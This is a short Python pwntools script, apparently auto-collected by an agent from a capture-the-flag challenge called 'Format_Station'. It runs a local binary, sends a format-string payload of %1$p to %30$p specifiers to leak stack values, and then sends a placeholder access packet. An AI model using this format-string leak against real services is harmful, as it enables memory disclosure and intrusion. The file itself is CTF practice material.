# Auto-curated by CHYing-agent ScriptCurator
# Origin challenge: pwn_Pwn_02.Format_Station_格式化空间站
# Source: poc_20260523_140235.py
# Language: python
# Score: 7
# Reasons: 脚本扩展名可执行; 包含可复用解题关键词: decode, extract, payload; 使用常见 CTF 编程/攻击库或接口
# Curated at: 2026-05-29T15:49:19+08:00
# Digest: 2127b4f513d0

from pwn import *
context.log_level='error'
io=process('extracted_zip/format_station')
print(io.recvuntil(b'Send your format beacon:',timeout=2).decode(errors='ignore'))
payload=b'.'.join([f'%{i}$p'.encode() for i in range(1,31)])+b'\n'
io.send(payload)
out=io.recvuntil(b'Send your access packet:',timeout=2)
print(out.decode(errors='ignore'))
io.send(b'AAAA\n')
print(io.recvall(timeout=1).decode(errors='ignore'))